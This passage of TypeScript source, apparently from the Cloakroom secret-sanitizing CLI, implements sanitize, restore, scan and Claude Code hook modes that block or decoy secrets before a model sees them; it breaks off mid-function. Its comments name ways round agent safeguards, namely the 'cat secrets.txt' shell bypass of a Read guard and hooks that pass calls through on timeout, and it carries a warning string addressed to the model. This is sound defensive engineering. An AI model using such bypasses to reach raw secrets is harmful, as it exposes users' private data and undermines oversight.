// Command implementations. Each returns an exit code. All plaintext handling
// delegates to @cloakroom/core (src/core) — the same engine the browser uses.

import {
  engine,
  encryptBridge,
  decryptBridge,
  detectAll,
  findListedDecoys,
  isLikelyDecoy,
  type AuditItem,
  type EntityType,
  type MappingEntry,
  type RestoreSegment,
  type SanitizeOptions,
  type CustomTerm,
} from '../core/index';
import {
  dropSessionKey,
  loadSessionMapping,
  saveSessionMapping,
  SessionLockError,
  withSessionLock,
} from './session';
import { loadPacks, packPaths, type PackOptions } from './packs';
import { decodeInput, refusalReason } from './decode';
import { rewriteForExitCode, type RewriteResult } from './exitcode';
import { existsSync } from 'node:fs';
import { Worker, parentPort } from 'node:worker_threads';
import { readFile } from 'node:fs/promises';
import { listFlag, numberFlag, type ParsedArgs } from './args';
import {
  CliError,
  err,
  out,
  readBridge,
  readInput,
  readStdin,
  resolvePassphrase,
  writeBridge,
} from './io';

function requireBridge(flags: ParsedArgs['flags']): string {
  const b = flags['bridge'];
  if (typeof b !== 'string') {
    throw new CliError('Missing required --bridge <path> (the encrypted mapping file).');
  }
  return b;
}

export async function buildOptions(flags: ParsedArgs['flags']): Promise<SanitizeOptions> {
  const mode = flags['mode'];
  if (mode !== undefined && mode !== 'realistic' && mode !== 'token') {
    throw new CliError(`--mode must be 'realistic' or 'token', got '${String(mode)}'.`);
  }
  const packs = await loadPacks(packPaths(flags['pack']));
  const customTerms: CustomTerm[] = [
    ...packs.customTerms,
    ...(listFlag(flags['custom'])?.map((value) => ({ value })) ?? []),
  ];
  const whitelist = [...packs.whitelist, ...(listFlag(flags['whitelist']) ?? [])];
  return {
    mode: (mode as 'realistic' | 'token' | undefined) ?? 'realistic',
    enabledTypes: listFlag(flags['types']) as EntityType[] | undefined,
    whitelist: whitelist.length ? whitelist : undefined,
    customTerms: customTerms.length ? customTerms : undefined,
    minConfidence: numberFlag(flags['min-confidence']),
  };
}

function renderAudit(audit: AuditItem[]): string {
  if (audit.length === 0) return 'No sensitive values detected.';
  const rows = audit
    .slice()
    .sort((a, b) => a.type.localeCompare(b.type))
    .map((a) => `  ${a.type.padEnd(12)} ${String(a.count).padStart(3)}×  ${a.preview}  → ${a.placeholder}`);
  return `Detected ${audit.length} distinct value(s):\n${rows.join('\n')}`;
}

export async function cmdSanitize(args: ParsedArgs): Promise<number> {
  const bridgePath = requireBridge(args.flags);
  const opts = await buildOptions(args.flags);
  const text = await readInput(args.input);
  const merge = args.flags['merge'] === true;

  // The bridge is the ONLY key that can restore earlier sanitized text.
  // Overwriting one silently is unrecoverable data loss, so refuse unless the
  // user chose to accumulate (--merge) or explicitly discard (--force).
  if (existsSync(bridgePath) && !merge && args.flags['force'] !== true) {
    throw new CliError(
      `${bridgePath} already exists. Use --merge to accumulate into it ` +
        `(keeps earlier text restorable) or --force to overwrite and discard the old mapping.`,
    );
  }

  // One passphrase for the whole op: needed to decrypt the prior bridge (merge)
  // and to re-encrypt the result.
  const pass = await resolvePassphrase(merge && existsSync(bridgePath) ? 'decrypt' : 'encrypt');

  if (merge && existsSync(bridgePath)) {
    const prior = await loadMapping(bridgePath, pass);
    opts.priorMapping = prior;
  }

  const result = engine.sanitize(text, opts);

  const blob = await encryptBridge(result.mapping, pass, opts.mode ?? 'realistic');
  await writeBridge(bridgePath, blob);

  if (args.flags['json']) {
    out(JSON.stringify({ sanitized: result.sanitized, audit: result.audit, bridge: bridgePath }));
  } else {
    out(result.sanitized);
    if (args.flags['audit']) err('\n' + renderAudit(result.audit));
    err(`\nMapping saved (encrypted) → ${bridgePath}`);
  }
  return 0;
}

export async function cmdRestore(args: ParsedArgs): Promise<number> {
  const bridgePath = requireBridge(args.flags);
  const text = await readInput(args.input);

  const blob = await readBridge(bridgePath);
  const pass = await resolvePassphrase('decrypt');
  let bridge;
  try {
    bridge = await decryptBridge(blob, pass);
  } catch {
    throw new CliError('Decryption failed — wrong passphrase or corrupt bridge file.');
  }

  const restored = engine.desanitize(text, bridge.mapping);
  const gaps = engine.reverseGaps(text, bridge.mapping);

  if (args.flags['json']) {
    out(
      JSON.stringify({
        restored,
        unrestored: gaps.map((g) => ({ type: g.type, placeholder: g.placeholder })),
      }),
    );
  } else {
    out(restored);
    if (gaps.length > 0) {
      err(
        `\n⚠ ${gaps.length} value(s) never reappeared in the input and could not be restored ` +
          `(the model may have paraphrased or dropped them): ${gaps.map((g) => g.type).join(', ')}`,
      );
    }
  }
  return 0;
}

export async function cmdScan(args: ParsedArgs): Promise<number> {
  const opts = await buildOptions(args.flags);
  // Accept MANY files (pre-commit passes the staged filenames); no files = stdin.
  const files = args.inputs.length > 0 ? args.inputs : [undefined];

  let total = 0;
  const perFile: Array<{ file: string; audit: AuditItem[] }> = [];
  for (const f of files) {
    const text = await readInput(f);
    // Detect-only: reuse the engine but discard the mapping entirely.
    const { audit, mapping } = engine.sanitize(text, opts);
    // `audit` and `mapping` are parallel arrays.
    const index = new Map(mapping.map((e, i) => [entryKey(e), i]));
    for (const e of valuesAfterReservedHosts(mapping, opts)) {
      const i = index.get(entryKey(e));
      if (i !== undefined) {
        audit[i].count += e.count;
      } else {
        audit.push({
          type: e.type,
          placeholder: e.placeholder,
          detector: 'mixed',
          confidence: 1,
          count: e.count,
          preview: maskPreview(e.original),
        });
      }
    }
    total += audit.length;
    perFile.push({ file: f ?? '-', audit });
  }

  if (args.flags['json']) {
    out(JSON.stringify({ found: total, files: perFile }));
  } else {
    for (const r of perFile) {
      if (files.length > 1 && r.audit.length > 0) err(`${r.file}:`);
      if (files.length === 1 || r.audit.length > 0) err(renderAudit(r.audit));
    }
    if (files.length > 1 && total === 0) err('No sensitive values detected.');
  }
  // Exit 3 on any hit so `cloak scan` composes as a pre-commit / CI guardrail.
  return total > 0 ? 3 : 0;
}

export async function cmdInspect(args: ParsedArgs): Promise<number> {
  const bridgePath = requireBridge(args.flags);
  const blob = await readBridge(bridgePath);
  const pass = await resolvePassphrase('decrypt');
  let bridge;
  try {
    bridge = await decryptBridge(blob, pass);
  } catch {
    throw new CliError('Decryption failed — wrong passphrase or corrupt bridge file.');
  }

  // Re-derive a masked audit from the mapping; never print originals in full.
  const audit: AuditItem[] = bridge.mapping.map((e) => ({
    type: e.type,
    placeholder: e.placeholder,
    detector: 'bridge',
    confidence: 1,
    count: e.count,
    preview: maskPreview(e.original),
  }));

  if (args.flags['json']) {
    out(JSON.stringify({ mode: bridge.mode, createdAt: bridge.createdAt, audit }));
  } else {
    err(`Bridge: ${bridgePath}  (mode=${bridge.mode}, created ${bridge.createdAt})`);
    err(renderAudit(audit));
  }
  return 0;
}

// Local copy of the engine's masking so inspect never depends on engine internals.
function maskPreview(value: string): string {
  if (value.length <= 4) return value[0] + '█'.repeat(Math.max(1, value.length - 1));
  return value.slice(0, 2) + '█'.repeat(Math.min(8, value.length - 4)) + value.slice(-2);
}

/** Decrypt a bridge file and return just its mapping. */
async function loadMapping(path: string, pass: string): Promise<MappingEntry[]> {
  const blob = await readBridge(path);
  try {
    return (await decryptBridge(blob, pass)).mapping;
  } catch {
    throw new CliError('Decryption failed — wrong passphrase or corrupt bridge file.');
  }
}

// ---------------------------------------------------------------------------
// Claude Code hook mode: `cloak hook <guard|sanitize|restore|command>`
//
// Reads a Claude Code hook event as JSON on stdin and writes a hook-response
// JSON on stdout. Keeps all logic in this one zero-dependency Node binary so
// the hooks need no jq/bash glue. Session state (the accumulating mapping) is
// an encrypted bridge at $CLOAK_SESSION_BRIDGE, unlocked by $CLOAK_PASS.
// ---------------------------------------------------------------------------

interface HookEvent {
  hook_event_name?: string;
  tool_name?: string;
  tool_input?: Record<string, unknown>;
  /**
   * PostToolUse payload field. Claude Code sends `tool_response` (verified
   * against the installed binary's schema: {hook_event_name:"PostToolUse",
   * tool_name, tool_input, tool_response, tool_use_id}); `tool_result` is
   * accepted as a fallback for other harnesses.
   */
  tool_response?: unknown;
  tool_result?: unknown;
  /** PostToolUseFailure text. */
  error?: unknown;
}

function emit(obj: unknown): void {
  out(JSON.stringify(obj));
}

function sessionBridge(): { path: string; pass: string } | null {
  const path = process.env.CLOAK_SESSION_BRIDGE;
  const pass = process.env.CLOAK_PASS;
  if (!path || !pass) return null;
  return { path, pass };
}

/** Path and metadata fields of the built-in tools: kept as they are. */
const KEPT_FIELDS: ReadonlySet<string> = new Set([
  // paths
  'filePath', 'file_path', 'path', 'notebook_path', 'filenames', 'cwd', 'outputDir',
  'outputFile', 'output_file', 'rawOutputPath', 'persistedOutputPath',
  // metadata
  'type', 'mode', 'status', 'retrieval_status', 'task_type', 'task_id', 'taskId', 'shellId',
  'bash_id', 'backgroundTaskId', 'cellType', 'cell_type', 'cell_id', 'output_type', 'language',
  'media_type', 'mimeType', 'timestamp',
]);
/** The same for MCP tools, whose other field names are chosen by the server. */
const MCP_KEPT_FIELDS: ReadonlySet<string> = new Set(['type', 'mimeType', 'media_type']);
/** Fields holding base64 file data. */
const ENCODED_FIELDS: ReadonlySet<string> = new Set(['base64', 'image_data']);

/** Only base64 characters and whitespace. A single scan, so linear time. */
const isBase64 = (s: string): boolean => !/[^A-Za-z0-9+/=\s]/.test(s);

/** Is this object's `data` an image or audio payload, going by its MIME type? */
function hasMediaType(holder: Record<string, unknown>): boolean {
  return [holder['mimeType'], holder['media_type']].some(
    (t) => typeof t === 'string' && (t.startsWith('image/') || t.startsWith('audio/')),
  );
}

/**
 * Deep-copy a tool_response, applying `fn` to every string value except path,
 * metadata and encoded-data fields. Claude Code VALIDATES a hook's
 * updatedToolOutput against the tool's output schema (mismatch → the hook's
 * output is ignored), so the copy has the SAME shape: only string values change.
 * `found` reports whether any string was passed to `fn` — false for e.g. an
 * image read (`file.base64`), which has nothing cloak can sanitize.
 */
function transformResponseText(
  resp: unknown,
  toolName: string | undefined,
  fn: (s: string) => string,
): { updated: unknown; found: boolean } {
  const kept = toolName?.startsWith('mcp__') ? MCP_KEPT_FIELDS : KEPT_FIELDS;
  let found = false;
  // `field` is the name the value sits under, carried through arrays; `holder`
  // is the object that has the value directly as a field.
  const walk = (value: unknown, field?: string, holder?: Record<string, unknown>): unknown => {
    if (typeof value === 'string') {
      if (field !== undefined) {
        if (kept.has(field)) return value;
        const encoded = ENCODED_FIELDS.has(field) || (field === 'data' && holder !== undefined && hasMediaType(holder));
        if (encoded && isBase64(value)) return value;
      }
      found = true;
      return fn(value);
    }
    if (Array.isArray(value)) return value.map((item) => walk(item, field));
    if (value && typeof value === 'object') {
      const obj = value as Record<string, unknown>;
      return Object.fromEntries(Object.entries(obj).map(([k, v]) => [k, walk(v, k, obj)]));
    }
    return value;
  };
  const updated = walk(resp);
  return { updated, found };
}

/** A hook response object to serialize to stdout, or null for a no-op. */
type HookResponse = Record<string, unknown> | null;

const HOOK_MODES = ['guard', 'sanitize', 'restore', 'command'] as const;
type HookMode = (typeof HOOK_MODES)[number];

/** What a hook worker runs: everything it needs, structured-clone safe. */
export interface HookJob {
  mode: HookMode;
  evt: HookEvent;
  packFlag?: string | true;
  /** When the hook must have answered, in epoch ms. Default: now + 20 s. */
  deadlineAt?: number;
}

/** Seconds a hook may work before it gives up and fails closed. */
const DEFAULT_DEADLINE_S = 20;
const TIMED_OUT = Symbol('timed out');
const defaultDeadlineAt = (): number => Date.now() + DEFAULT_DEADLINE_S * 1000;
const BRIDGE_BUSY = 'the session bridge is in use by another hook and did not become free in time';

export async function runHookMode(job: HookJob): Promise<HookResponse> {
  switch (job.mode) {
    case 'guard':
      return hookGuard(job.evt, job.packFlag);
    case 'sanitize':
      return hookSanitize(job.evt, job.packFlag, job.deadlineAt);
    case 'restore':
      return hookRestore(job.evt, job.deadlineAt);
    case 'command':
      return hookCommand(job.evt);
  }
}

const isFailureEvent = (evt: HookEvent): boolean => evt.hook_event_name === 'PostToolUseFailure';

/** Fixed text: it must never quote the error it is about. */
const FAILURE_WARNING =
  'Cloakroom did not check this error text, so it may contain real secrets or personal data. ' +
  'Do not repeat or use any such values, and tell the user that unchecked error text reached you.';

function failureWarning(): HookResponse {
  return { hookSpecificOutput: { hookEventName: 'PostToolUseFailure', additionalContext: FAILURE_WARNING } };
}

/** PostToolUseFailure: add a fixed warning when error text reached the model. */
export function hookFailure(evt: HookEvent): HookResponse {
  return typeof evt.error === 'string' && evt.error !== '' ? failureWarning() : null;
}

function preToolUse(fields: Record<string, unknown>): HookResponse {
  return { hookSpecificOutput: { hookEventName: 'PreToolUse', ...fields } };
}

function denyCall(reason: string): HookResponse {
  return preToolUse({ permissionDecision: 'deny', permissionDecisionReason: `Cloakroom: ${reason}` });
}

/**
 * Rewrite a Bash tool_input so that a failing command still ends in 0 and its
 * text reaches the PostToolUse hooks.
 */
function rewriteBashInput(input: Record<string, unknown>, command: string): RewriteResult {
  // A background call returns at once; rewriting it would only make the task's
  // reported status always 0.
  const noBackground = ['1', 'true'].includes(process.env.CLAUDE_CODE_DISABLE_BACKGROUND_TASKS ?? '');
  if (input['run_in_background'] === true && !noBackground) return { kind: 'unchanged' };
  try {
    return rewriteForExitCode(command);
  } catch {
    return { kind: 'refused', reason: 'the command could not be prepared for the output check.' };
  }
}

/** PreToolUse, Bash: rewrite only. No session env needed. */
export async function hookCommand(evt: HookEvent): Promise<HookResponse> {
  if (isFailureEvent(evt)) return hookFailure(evt);
  const input = evt.tool_input;
  const command = input?.['command'];
  if (evt.tool_name !== 'Bash' || !input || typeof command !== 'string') return null;
  const result = rewriteBashInput(input, command);
  if (result.kind === 'refused') return denyCall(result.reason);
  if (result.kind === 'unchanged') return null;
  return preToolUse({ updatedInput: { ...input, command: result.command } });
}

/**
 * The fail-closed response for any hook mode that couldn't finish: withhold
 * the text of a PostToolUse output, deny a PreToolUse call. A failed call's
 * error text can't be withheld, so that event gets the warning.
 */
export function hookFailClosed(evt: HookEvent, why: string): HookResponse {
  if (isFailureEvent(evt)) return failureWarning();
  const resp = evt.tool_response ?? evt.tool_result;
  if (evt.hook_event_name !== 'PreToolUse' && resp !== undefined && resp !== null) {
    const msg = `[cloak: output withheld from context — ${why}]`;
    const { updated, found } = transformResponseText(resp, evt.tool_name, (s) => (s ? msg : s));
    if (!found) return null; // nothing text-bearing (e.g. an image read) → nothing to leak
    return { hookSpecificOutput: { hookEventName: 'PostToolUse', updatedToolOutput: updated } };
  }
  return {
    hookSpecificOutput: {
      hookEventName: 'PreToolUse',
      permissionDecision: 'deny',
      permissionDecisionReason: `Cloakroom: ${why}. Blocked rather than let it through unchecked.`,
    },
  };
}

/**
 * Run a hook job under a deadline. The engine's work is synchronous, so a
 * timer on the same thread could never interrupt it: the job runs in a worker
 * thread (the bundled CLI re-loading itself) that is terminated when the
 * deadline passes. Without this, a slow hook ran into Claude Code's own
 * timeout, and Claude Code lets the call through when a hook times out —
 * verified on 2.1.310 for both PreToolUse (the Read happened) and PostToolUse
 * (the raw output reached the model).
 *
 * Under the test runner the source is TypeScript and can't be loaded as a
 * worker, so the job runs inline there (no deadline).
 */
async function runWithDeadline(job: HookJob, ms: number): Promise<HookResponse | typeof TIMED_OUT> {
  if (!import.meta.url.endsWith('.mjs')) return runHookMode(job);
  const worker = new Worker(new URL(import.meta.url), { workerData: { cloakHookJob: job } });
  return new Promise((resolve, reject) => {
    const timer = setTimeout(() => {
      void worker.terminate();
      resolve(TIMED_OUT);
    }, ms);
    worker.once('message', (m: { response?: HookResponse; error?: string }) => {
      clearTimeout(timer);
      void worker.terminate();
      if (m.error !== undefined) reject(new Error(m.error));
      else resolve(m.response ?? null);
    });
    worker.once('error', (e) => {
      clearTimeout(timer);
      reject(e);
    });
  });
}

/** Worker-thread side of runWithDeadline. Called by the CLI entry point. */
export function runHookWorker(job: HookJob): void {
  runHookMode(job).then(
    (response) => parentPort!.postMessage({ response }),
    (e) => parentPort!.postMessage({ error: e instanceof Error ? e.message : String(e) }),
  );
}

export async function cmdHook(args: ParsedArgs): Promise<number> {
  const mode = args.input;
  if (mode === 'end') {
    // SessionEnd sends an event too, but nothing in it matters here. Drain it
    // (unless run by hand at a terminal) so Claude Code's write doesn't fail.
    if (!process.stdin.isTTY) await readStdin().catch(() => '');
    return hookEnd();
  }
  if (!HOOK_MODES.includes(mode as HookMode)) {
    err(`Unknown hook mode: ${String(mode)} (expected guard|sanitize|restore|command|end)`);
    return 2;
  }
  let evt: HookEvent;
  try {
    evt = JSON.parse(await readStdin()) as HookEvent;
  } catch {
    // Can't tell what the tool call was, so we can't build a withhold/deny
    // response. Exit 2 is Claude Code's blocking error: it stops a PreToolUse
    // call outright (for PostToolUse it can only surface this message).
    err('cloak hook: malformed hook event on stdin; blocking rather than passing it through.');
    return 2;
  }
  const deadlineS = numberFlag(args.flags['deadline']) ?? DEFAULT_DEADLINE_S;
  let response: HookResponse;
  try {
    const deadlineAt = Date.now() + deadlineS * 1000;
    const r = await runWithDeadline(
      { mode: mode as HookMode, evt, packFlag: args.flags['pack'], deadlineAt },
      deadlineS * 1000,
    );
    response = r === TIMED_OUT ? hookFailClosed(evt, `cloak hook ${mode} took longer than ${deadlineS}s`) : r;
  } catch (e) {
    // Backstop for anything the modes' own fail-closed paths didn't catch. An
    // escaped error would exit 1, which Claude Code treats as non-blocking:
    // the call proceeds and the output reaches the model.
    err(`cloak hook ${mode}: ${e instanceof Error ? e.message : String(e)}; blocking.`);
    return 2;
  }
  if (response) emit(response);
  return 0;
}

/**
 * End of session (SessionEnd): delete the cached session key, so the raw key
 * that decrypts the session bridge doesn't outlive the session. Leftover temp
 * files of the keyfile are deleted too. The bridge itself stays (still
 * passphrase-encrypted). SessionEnd can't block anything, so a failure is only
 * reported, with exit 1.
 */
export async function hookEnd(): Promise<number> {
  const path = process.env.CLOAK_SESSION_BRIDGE;
  if (!path) return 0;
  try {
    await dropSessionKey(path);
    return 0;
  } catch (e) {
    err(`cloak hook end: could not delete every session key file: ${e instanceof Error ? e.message : String(e)}`);
    return 1;
  }
}

const NO_PACKS: PackOptions = { customTerms: [], whitelist: [] };

/** Resolve term packs for a hook: $CLOAK_PACKS plus an optional --pack flag
 *  on the hook's command line. Throws CliError on an unreadable pack. */
async function hookPacks(packFlag?: string | true): Promise<PackOptions> {
  return loadPacks(packPaths(packFlag));
}

/** Were packs explicitly configured (so a load failure must fail closed)? */
function packsConfigured(packFlag?: string | true): boolean {
  return Boolean(process.env.CLOAK_PACKS) || typeof packFlag === 'string';
}

/** A copy of `url` with the scheme and host of every http(s) URL on a reserved host replaced by `~`. */
function withoutReservedHosts(url: string): string {
  // Created per call: these carry lastIndex state.
  const start = /\bhttps?:\/\//gi;
  // Scheme, host and trailing dot; the port stays in the text, to be checked.
  const schemeAndHost = /https?:\/\/[\p{L}\p{M}\p{N}._-]+?\.?(?=(?::\d*)?(?:[/?#]|$))/iuy;
  const parts: string[] = [];
  let last = 0;
  let m: RegExpExecArray | null;
  while ((m = start.exec(url)) !== null) {
    schemeAndHost.lastIndex = m.index;
    const host = schemeAndHost.exec(url)?.[0];
    // Not reserved: the search goes on directly after this `://`.
    if (host === undefined || !isLikelyDecoy('URL', host)) continue;
    // `~` can't be part of a scheme or host, so no new URL forms around it.
    parts.push(url.slice(last, m.index), '~');
    last = m.index + host.length;
    start.lastIndex = last;
  }
  parts.push(url.slice(last));
  return parts.join('');
}

/** What is found after the host of the reserved-host URLs in `mapping`. */
function valuesAfterReservedHosts(mapping: MappingEntry[], opts: SanitizeOptions): MappingEntry[] {
  const found: MappingEntry[] = [];
  const reservedPlaceholders: string[] = [];
  let pending = mapping;
  for (;;) {
    const rests: string[] = [];
    for (const e of pending) {
      reservedPlaceholders.push(e.placeholder);
      if (e.type !== 'URL' || !isLikelyDecoy(e.type, e.original)) continue;
      const rest = withoutReservedHosts(e.original);
      if (rest.length < e.original.length) rests.push(rest);
      else found.push(e); // the host could not be removed
    }
    if (rests.length === 0) return mergeEntries(found);
    // One call for all URLs, so pack terms are compiled once. The separator
    // keeps a match from running from one URL into the next.
    pending = engine.sanitize(rests.join('\n"\n'), { ...opts, reservedPlaceholders }).mapping;
    for (const e of pending) {
      if (!isLikelyDecoy(e.type, e.original)) found.push(e);
    }
  }
}

const entryKey = (e: MappingEntry): string => `${e.type} ${e.original}`;

/** Combine entries with the same type and original, adding their counts. The first entry's order and placeholder are kept. */
function mergeEntries(...lists: MappingEntry[][]): MappingEntry[] {
  const merged = new Map<string, MappingEntry>();
  for (const list of lists) {
    for (const e of list) {
      const existing = merged.get(entryKey(e));
      if (existing) existing.count += e.count;
      else merged.set(entryKey(e), { ...e });
    }
  }
  return [...merged.values()];
}

/**
 * Detect real secrets in a text, ignoring Cloakroom's own reserved-range decoys
 * (already-sanitized content must not re-trip the guard). A URL on a reserved
 * host is ignored as a whole, but what follows its host is checked. Pack terms
 * count as secrets; pack whitelist entries never do.
 */
function realSecretsIn(text: string, packs: PackOptions = NO_PACKS): MappingEntry[] {
  const opts: SanitizeOptions = { customTerms: packs.customTerms, whitelist: packs.whitelist };
  const { mapping } = engine.sanitize(text, opts);
  return mergeEntries(
    mapping.filter((m) => !isLikelyDecoy(m.type, m.original)),
    valuesAfterReservedHosts(mapping, opts),
  );
}

/**
 * Guard: keep raw secrets out of the model's context WITHOUT needing a session
 * bridge or env — it never transforms, it only blocks/withholds.
 *   - PreToolUse (Read): deny reading a secret-laden file, a PDF, or a file
 *     that cannot be read as UTF-8 or UTF-16 text (images excepted).
 *   - PostToolUse (Bash/PowerShell/Grep/task/MCP output): if the tool's output
 *     contains secrets, replace it with a short notice so the raw text never reaches the model. This closes
 *     the `cat secrets.txt`-via-shell bypass of the Read guard.
 * Fail-CLOSED on internal errors, like the transparent hooks: an error used to
 * return "allow", which let exactly the output the guard exists to stop through.
 */
export async function hookGuard(evt: HookEvent, packFlag?: string | true): Promise<HookResponse> {
  if (isFailureEvent(evt)) return hookFailure(evt);
  // Term packs: if explicitly configured but unreadable, fail CLOSED — a
  // silently-skipped pack means silently-unguarded names.
  let packs = NO_PACKS;
  try {
    packs = await hookPacks(packFlag);
  } catch {
    if (packsConfigured(packFlag)) return hookFailClosed(evt, 'cloak guard: term packs unreadable ($CLOAK_PACKS / --pack)');
  }
  try {
    // PostToolUse branch: scan tool output, withhold if it carries real secrets.
    const resp = evt.tool_response ?? evt.tool_result;
    if (evt.hook_event_name === 'PostToolUse' && resp !== undefined && resp !== null) {
      const found = new Map<string, MappingEntry>();
      transformResponseText(resp, evt.tool_name, (s) => {
        for (const m of realSecretsIn(s, packs)) found.set(`${m.type}:${m.original}`, m);
        return s;
      });
      if (found.size === 0) return null;
      const types = [...new Set([...found.values()].map((m) => m.type))].join(', ');
      const notice =
        `[cloak guard: this output contained ${found.size} PII/secret value(s) (${types}) ` +
        `and was withheld from context. Run the command through 'cloak sanitize' (or enable ` +
        `the transparent profile) to work on a decoyed copy, or ask the user how to proceed.]`;
      const { updated } = transformResponseText(resp, evt.tool_name, (s) => (s ? notice : s));
      return { hookSpecificOutput: { hookEventName: 'PostToolUse', updatedToolOutput: updated } };
    }

    // PreToolUse branch: deny reading a file that holds secrets or can't be scanned.
    const file = evt.tool_input?.['file_path'];
    if (typeof file !== 'string' || !existsSync(file)) return null;
    const deny = (reason: string): HookResponse => ({
      hookSpecificOutput: {
        hookEventName: 'PreToolUse',
        permissionDecision: 'deny',
        permissionDecisionReason: reason,
      },
    });
    const bytes = await readFile(file);
    const input = decodeInput(bytes, file);
    if (input.kind !== 'text') return deny(`Cloakroom: ${refusalReason(input.kind, file)}`);
    let secrets = realSecretsIn(input.text, packs);
    // A reader may treat the file as UTF-8, so both readings are checked.
    if (secrets.length === 0 && input.encoding !== 'utf-8') {
      secrets = realSecretsIn(bytes.toString('utf8'), packs);
    }
    if (secrets.length === 0) return null;
    const types = [...new Set(secrets.map((m) => m.type))].join(', ');
    return deny(
      `Cloakroom: ${file} contains ${secrets.length} PII/secret value(s) (${types}). ` +
        `Sanitize it with 'cloak sanitize' first, or read a redacted copy — ` +
        `don't pull raw secrets into the model's context.`,
    );
  } catch {
    return hookFailClosed(evt, 'cloak guard hit an internal error');
  }
}

/**
 * PostToolUse sanitize: replace a tool's output with a sanitized version before
 * the model sees it, accumulating the mapping into the session bridge.
 * Fail-CLOSED: if sanitization can't run, withhold the raw output rather than
 * leak it.
 */
export async function hookSanitize(
  evt: HookEvent,
  packFlag?: string | true,
  deadlineAt?: number,
): Promise<HookResponse> {
  if (isFailureEvent(evt)) return hookFailure(evt);
  const resp = evt.tool_response ?? evt.tool_result;
  if (resp === undefined || resp === null) return null;

  // Fail-CLOSED contract: if this hook is wired up (the profile matched this
  // tool) but we cannot sanitize — env missing, bridge unreadable, any error —
  // we withhold the text rather than let raw secrets flow into context.
  const withhold = (why: string): HookResponse => hookFailClosed({ ...evt, hook_event_name: 'PostToolUse' }, why);

  const session = sessionBridge();
  if (!session) {
    return withhold('transparent mode is installed but $CLOAK_SESSION_BRIDGE / $CLOAK_PASS are not set');
  }
  // Fail closed on unreadable packs: missing terms would sanitize incompletely.
  let packs = NO_PACKS;
  try {
    packs = await hookPacks(packFlag);
  } catch {
    if (packsConfigured(packFlag)) return withhold('term packs unreadable ($CLOAK_PACKS / --pack)');
  }
  try {
    // Locked from load to save, so parallel hooks each extend the latest mapping.
    return await withSessionLock(session.path, deadlineAt ?? defaultDeadlineAt(), async (lock) => {
      // Key-cached session load: PBKDF2 runs once per session, not twice per tool call.
      const { mapping: prior, crypto: sc } = await loadSessionMapping(session.path, session.pass);
      let mapping = prior;
      const { updated, found } = transformResponseText(resp, evt.tool_name, (s) => {
        const r = engine.sanitize(s, {
          priorMapping: mapping,
          customTerms: packs.customTerms,
          whitelist: packs.whitelist,
        });
        mapping = r.mapping; // accumulate across all checked strings
        return r.sanitized;
      });
      if (!found) return null;
      await saveSessionMapping(session.path, sc, mapping, lock);
      return { hookSpecificOutput: { hookEventName: 'PostToolUse', updatedToolOutput: updated } };
    });
  } catch (e) {
    if (e instanceof SessionLockError) return withhold(BRIDGE_BUSY);
    return withhold('sanitization failed (wrong $CLOAK_PASS or corrupt session bridge?)');
  }
}

/** tool_input fields the restore hook re-inflates (Write/Edit text + Bash commands). */
const RESTORE_FIELDS = ['content', 'new_string', 'old_string', 'command'] as const;

/** Distinct values one file write may restore before it needs approval. */
export const MAX_SILENT_RESTORES = 25;

/** Reserved-range values in `text` that the session mapping doesn't hold, by type. */
function unissuedReservedValues(
  text: string, // the ORIGINAL field text, before restoring
  segs: RestoreSegment[],
  mapping: MappingEntry[],
): Map<string, Set<string>> {
  const known = new Set(mapping.flatMap((e) => [e.placeholder, e.original]));
  const placeholderLength = new Map(mapping.map((e) => [`${e.type}:${e.original}`, e.placeholder.length]));

  // Mark each character of a restored placeholder with that span's number, so
  // every match is checked against its own characters only, not every span.
  const owner = new Uint32Array(text.length);
  let pos = 0;
  segs.forEach((s, i) => {
    const length = s.restored ? placeholderLength.get(`${s.type}:${s.text}`)! : s.text.length;
    if (s.restored) owner.fill(i + 1, pos, pos + length);
    pos += length;
  });

  const unissued = new Map<string, Set<string>>();
  // The detector needs a word boundary and skips names; restoring needs neither.
  const candidates = [...detectAll(text).filter((m) => isLikelyDecoy(m.type, m.value)), ...findListedDecoys(text)];
  for (const m of candidates) {
    if (known.has(m.value)) continue;
    // Inside one restored placeholder: part of that decoy.
    if (owner[m.start] !== 0 && owner[m.start] === owner[m.end - 1]) continue;
    // Partly over a decoy: an extension of it (a path on a URL, a subdomain).
    // Not for addresses, where a longer one is a different address.
    const isAddress = m.type === 'IPV4' || m.type === 'IPV6';
    if (!isAddress && owner.subarray(m.start, m.end).some((n) => n !== 0)) continue;
    addValue(unissued, m.type, m.value);
  }
  return unissued;
}

function addValue(byType: Map<string, Set<string>>, type: string, value: string): void {
  const values = byType.get(type);
  if (values) values.add(value);
  else byType.set(type, new Set([value]));
}

function countValues(byType: Map<string, Set<string>>): number {
  return [...byType.values()].reduce((n, values) => n + values.size, 0);
}

/** "IPV4: 2, EMAIL: 1": types and counts, never the values. */
function typeCounts(byType: Map<string, Set<string>>): string {
  return [...byType].map(([type, values]) => `${type}: ${values.size}`).join(', ');
}

/**
 * PreToolUse restore: the model has been working over decoys, so a Write/Edit it
 * produces contains decoys. Re-inflate them to real values before the write hits
 * disk. A restored command always needs approval. A file write needs it when it
 * also holds reserved-range values the session mapping doesn't know, or restores
 * more than MAX_SILENT_RESTORES distinct values. Fail-CLOSED: if restore can't
 * run, DENY the write rather than persist decoy data into a real file.
 */
export async function hookRestore(evt: HookEvent, deadlineAt?: number): Promise<HookResponse> {
  if (isFailureEvent(evt)) return hookFailure(evt);
  const input = evt.tool_input ?? {};
  const hasText = RESTORE_FIELDS.some((k) => typeof input[k] === 'string');
  if (!hasText) return null;

  // Fail-CLOSED: if this hook is wired up but we can't restore, DENY the tool
  // call rather than let decoy values reach a real file or a real command.
  const deny = (why: string, hint = 'Check $CLOAK_SESSION_BRIDGE / $CLOAK_PASS.'): HookResponse => ({
    hookSpecificOutput: {
      hookEventName: 'PreToolUse',
      permissionDecision: 'deny',
      permissionDecisionReason: `Cloakroom: blocked this tool call rather than act on decoy values — ${why}. ${hint}`,
    },
  });

  const session = sessionBridge();
  if (!session) return deny('transparent mode is installed but the session env is not set');
  let mapping: MappingEntry[];
  try {
    // Locked because loading can create or replace the key file.
    mapping = await withSessionLock(session.path, deadlineAt ?? defaultDeadlineAt(), async () => {
      return (await loadSessionMapping(session.path, session.pass)).mapping;
    });
  } catch (e) {
    if (e instanceof SessionLockError) return deny(BRIDGE_BUSY, 'Try again.');
    return deny('restore failed (wrong $CLOAK_PASS or corrupt session bridge?)');
  }
  const updated: Record<string, unknown> = { ...input };
  const restoredTypes = new Map<string, Set<string>>(); // field → restored entity types
  const restoredValues = new Map<string, Set<string>>(); // entity type → originals, all fields
